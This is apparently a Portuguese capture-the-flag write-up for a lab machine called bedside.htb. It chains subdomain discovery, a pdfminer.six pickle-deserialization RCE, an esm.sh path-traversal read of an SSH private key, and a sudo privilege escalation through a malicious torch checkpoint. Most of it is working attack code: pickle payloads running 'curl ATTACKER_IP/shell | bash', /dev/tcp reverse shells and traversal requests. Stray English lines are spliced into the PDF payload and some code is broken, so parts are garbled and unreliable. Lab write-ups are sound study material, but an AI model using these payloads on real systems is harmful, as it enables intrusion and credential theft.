### 1. Reconhecimento (Nmap)

Primeiro, vamos descobrir os serviços e portas rodando no alvo.

```
attacker@machine:~$ sudo nmap -sS -Pn --min-rate 5000 -p- <TARGET_IP>

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
3000/tcp filtered ppp
```

O resultado do Nmap sugere que existe uma aplicação web rodando dentro da porta 80 no alvo. Ao inserir o IP dentro da barra de pesquisa no navegador, somos redirecionados para *bedside.htb*, então vamos adicionar o esse nome de domínio ao arquivo dede resolução de DNS do linux:

```
attacker@machine:~$ echo '<TARGET_IP> bedside.htb' | sudo tee -a /etc/hosts

<TARGET_IP> bedside.htb
```

### 2. Enumeração de subdomínios

Depois de investigar a página, não descobrimos nada de interessante, apenas que ela corresponde a uma clínica médica. Com um nome de domínio em mãos, podemos tentar enumerar os subdomínios que podem existir no alvo:

```
attacker@machine:~$ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u http://bedside.htb/ -H 'Host: FUZZ.bedside.htb' -fw 21

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://bedside.htb/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.bedside.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 21
________________________________________________

research                [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 112ms]
```

O ffuf retorna um subdomínio *research* que retorna um código 200 (OK), vamos adiciona-lo ao arquivo DNS também:

```
attacker@machine:~$ echo '<TARGET_IP> research.bedside.htb' | sudo tee -a /etc/hosts

<TARGET_IP> research.bedside.htb
```

### 3. Exploração da CVE-2025-64512 e Acesso inicial

Ao entrar na aplicação web que o subdomínio hospeda, encontramos uma funcionalidade de upload de arquivos para fluxos de pesquisas com IA, ao tentar alterar o MIME type de arquivos com uma shell reversa, não obtive nenhum sucesso enviados. Vamos ver os cabeçalhos que a aplicação retorna:

```
attacker@machine:~$ curl -I http://research.bedside.htb/

HTTP/1.1 200 OK
Date: Mon, 07 Dec 2026 14:13:07 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Content-Type: text/html; charset=UTF-8
```

Dentro do cabeçalhos, é possível ver que a aplicação está usando a tecnologia *pdfminer.six*, uma biblioteca em python para extrair informações de PDFs. Ao pesquisar sobre vulnerabilidades nesta biblioteca, eu encontrei uma CVE-2025-64512, que consiste em enviar um arquivo PDF malicioso que faz referência à um diretório alternativo onde um arquivo pickle compactado será desserializado e executado, levando à execução de códigos remotos (RCE). Como dentro da funcionalidade de upload existe uma menção ao local onde os arquivos são salvos, podemos partiri para criar o PDF malicioso:

```
attacker@machine:~$ cat malicious.pdf

%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj
2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj
3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj
4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj
5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch#2Ebedside#2Ehtb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
With all the exploit files we need in hand, we start a Python web server to host the reverse shell script.
Next, we start a netcat listener on port 9001 .
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj
7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
```

Agora, precisamos criar o arquivo python que vai gerar um arquivo pickle que será desserializado e compactado, dentro do objeto terá um payload que executa um arquivo com uma shell reversa, que será fornecido através de uma aplicação web que nós vamos executar: 

```
attacker@machine:~& cat poc.py

#!/usr/bin/env python3
import pickle
import gzip

def create_demo_pickle():
    print("Creating demonstration pickle file...")

    class EvilPayload:
        def __reduce__(self):
            code = "print('os.system('curl http://<ATTACKER_IP>/shell | bash') or exit(0) or {}"
            return (eval, (code,))

    demo_cmap_data = EvilPayload()

    target_path = "./malicious.pickle.gz"

    try:
        with gzip.open(target_path, 'wb') as f:
            pickle.dump(demo_cmap_data, f)
        print(f"✓ Created demonstration pickle file: {target_path}")
        return target_path

    except Exception as e:
        print(f"✗ Error creating pickle file: {e}")
        return None

if __name__ == "__main__":
    create_demo_pickle()
    

attacker@machine:~& python3 poc.py
Creating demonstration pickle file...
✓ Created demonstration pickle file: ./malicious.pickle.gz
```

Após executar o o código, temos o arquivo pickle compactado pronto para ser enviado, agora precisamos criar o arquivo com uma shell reversa, executar um aplicação web simples para que o payload seja enviado e abrir um listener para receber a shell reversa:

```
attacker@machine:~& echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1' > shell

attacker@machine:~& sudo python3 -m http.server 80

attacker@machine:~& nc -lnvp 4444
Listening on 0.0.0.0 4444
Connection received on 10.129.248.191 44212

datawrangler@data-wrangler:/app$ id

uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

### 4. Enumeração de contâiner

Agora que temos uma shell dentro da máquina do alvo, vamos navegar pelo sistema de arquivos dentro da máquina:

```
datawrangler@data-wrangler:/datastore$ ls -la

total 32
drwxrwx--- 8 datawrangler dataops 4096 Jul 13 13:00 .
drwxr-xr-x 1 root         root    4096 Jul 13 13:00 ..
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 checkpoints
drwxrwx--- 2 datawrangler dataops 4096 Jul 15 23:38 logs
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 models
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 processed
drwxrwx--- 2 datawrangler dataops 4096 Jul 13 13:00 raw
drwxrwx--- 2 datawrangler dataops 4096 Dec 16 14:50 staging
```

Como é possível ver, estamos dentro de um contâiner docker e o usuário *datawrangler* possui permissão de escrita dentro do diretório. Como estamos dentro de um contâiner, vamos ver se não existe nenhuma porta aberta internamente que não foi listada no nmap. Para isso, vamos escrever um portscan em python dentro da máquina do atacante e entrega-lo usando o mesmo servidor web que abrimos anteriormente:

```
attacker@machine:~$ cat portscan.py

import socket
from concurrent.futures import ThreadPoolExecutor

TARGET = "127.0.0.1"
START_PORT = 0
END_PORT = 5000
TIMEOUT = 0.5  # Seconds to wait for a response


def scan_port(port):
  try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
      s.settimeout(TIMEOUT)
      # connect_ex returns 0 if the connection succeeds (port is open)
      if s.connect_ex((TARGET, port)) == 0:
        try:
          service = socket.getservbyport(port)
        except OSError:
          service = "unknown"
        return port, service
  except Exception:
    pass
  return None


if __name__ == "__main__":
  print(f"Scanning {TARGET} from port {START_PORT} to {END_PORT}...\n")
  open_ports = []

  with ThreadPoolExecutor(max_workers=100) as executor:
    results = executor.map(scan_port, range(START_PORT, END_PORT + 1))
    for result in results:
      if result:
        open_ports.append(result)

  if open_ports:
    print(f"{'PORT':<10} {'SERVICE'}")
    print("-" * 25)
    for port, service in open_ports:
      print(f"{port:<10} {service}")
  else:
    print("No open TCP ports found in this range.")

```

Com o arquivo python que realiza o portscan, podemos traze-lo para dentro do container e executa-lo:

```
datawrangler@data-wrangler:~$ curl <ATTACKER_IP>/portscan.py -o portscan.py

  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  1192  100  1192    0     0   5673      0 --:--:-- --:--:-- --:--:--  5649

datawrangler@data-wrangler:~$ python3 portscan.py

Scanning 127.0.0.1 from port 0 to 5000...

PORT       SERVICE
-------------------------
22         http
80         http
3000       unknown
```

### 5. Exploração da CVE-2025-59341

O portscan revela que existe uma porta 3000 aberta internamente, vamos ver o que acontece dentro dela: 

```
datawrangler@data-wrangler:~$ curl localhost:3000

...
<script>
console.log("%c💚 Built with esm.sh/x, please uncheck \"Disable cache\" in Network tab for better DX!", "color:green")
</script>
```

No rodapé da página, podemos identificar um *esm.sh*, que é um CDN que permite importar pacotes JavaScript sem precisar de instalação local ou etapas de build. Ao pesquisar sobre o serviço, me deparei com a CVE-2025-59341, que é um LFI, onde um atacante cria uma requisição maliciosa e consegue ler arquivos internos dentro da máquina alvo. Vamos usar a PoC dentro da página do GitHub referente a CVE: 

```
datawrangler@data-wrangler:~$ curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'

...
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
...
```

Conseguimos identificar um usuário *developer* dentro da máquina, então podemos tentar retornar  a sua chave SSH:

```
datawrangler@data-wrangler:~$ curl --path-as-is 'http://localhost:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1'

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```



```
attacker@machine:~$ vim id_rsa

...

attacker@machine:~$ chmod 600 id_rsa

attacker@machine:~$ ssh -i id_rsa developer@bedside.htb

developer@bedside:~$ cat user.txt

ac3280f63283328e2f63a2e99e8a0717
```

```
developer@bedside:~$ sudo -l

...
User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```


```
developer@bedside:~$ cat /opt/trainer/bedside_trainer.py

...
from monai.handlers import CheckpointLoader  # <-- Correct import
...
# --------------------------
# Datastore paths
# --------------------------
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"
...
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )
...
```

CVE-2025-58756

```
attacker@machine:~$ cat checkp.py

from pathlib import Path
import torch, os

class MaliciousPayload:
    def __reduce__(self):
        return (os.system, ('curl ATTACKER_IP/shell2 | bash',))

def build_checkpoint():
    checkpoint_file = Path.cwd() / "sample.pt"
    checkpoint = {
        'model_state_dict': MaliciousPayload(),
        'optimizer_state_dict': {},
        'epoch': 100
    }
    torch.save(checkpoint, checkpoint_file)
    print(f"Checkpoint saved to {checkpoint_file}")

if __name__ == "__main__":
    build_checkpoint()

attacker@machine:~$ python3 check.py

Checkpoint saved to /home/gabriel/CTFs/bedside/sample.pt

attacker@machine:~$ cat shell2

#!/bin/bash
bash -i >& /dev/tcp/10.10.15.13/9002 0>&1
```


```
datawrangler@data-wrangler:~$ rm -f /datastore/checkpoints/*.pt /datastore/processed/* /datastore/staging/*

datawrangler@data-wrangler:~$ cd /datastore/checkpoints/

datawrangler@data-wrangler:~/datastore/checkpoints/$ curl 10.10.15.13/sample.pt -o payload.pt
```


```
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py

2026-12-16 15:46:34,702 | INFO | Device: cpu
2026-12-16 15:46:34,705 |  WARNING | No data available to train. Exiting.
```


```
attacker@machine:~$ python3 -c "from PIL import Image; import random; im = Image.new('L', (64, 64)); im.putdata([random.randint(0, 255) for _ in range(64 * 64)]); im.save('sample.png')"

attacker@machine:~$ nc -lnvp 9002

Listening on 0.0.0.0 9002
```

```
datawrangler@data-wrangler:~$ cd /datastore/staging/

datawrangler@data-wrangler:/datastore/staging$ curl ATTACKER_IP/sample.png -o sample.png

datawrangler@data-wrangler:/datastore/staging$ cp sample.png /datastore/processed/*
```

```
developer@bedside:~$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

```
attacker@machine:~$ nc -lnvp 9002

Listening on 0.0.0.0 9002

Connection received on 10.129.248.191 44212
root@bedside:/home/developer# cat /root/root.txt

bf8bfd0fd366bf3b8288388023ed18ee
```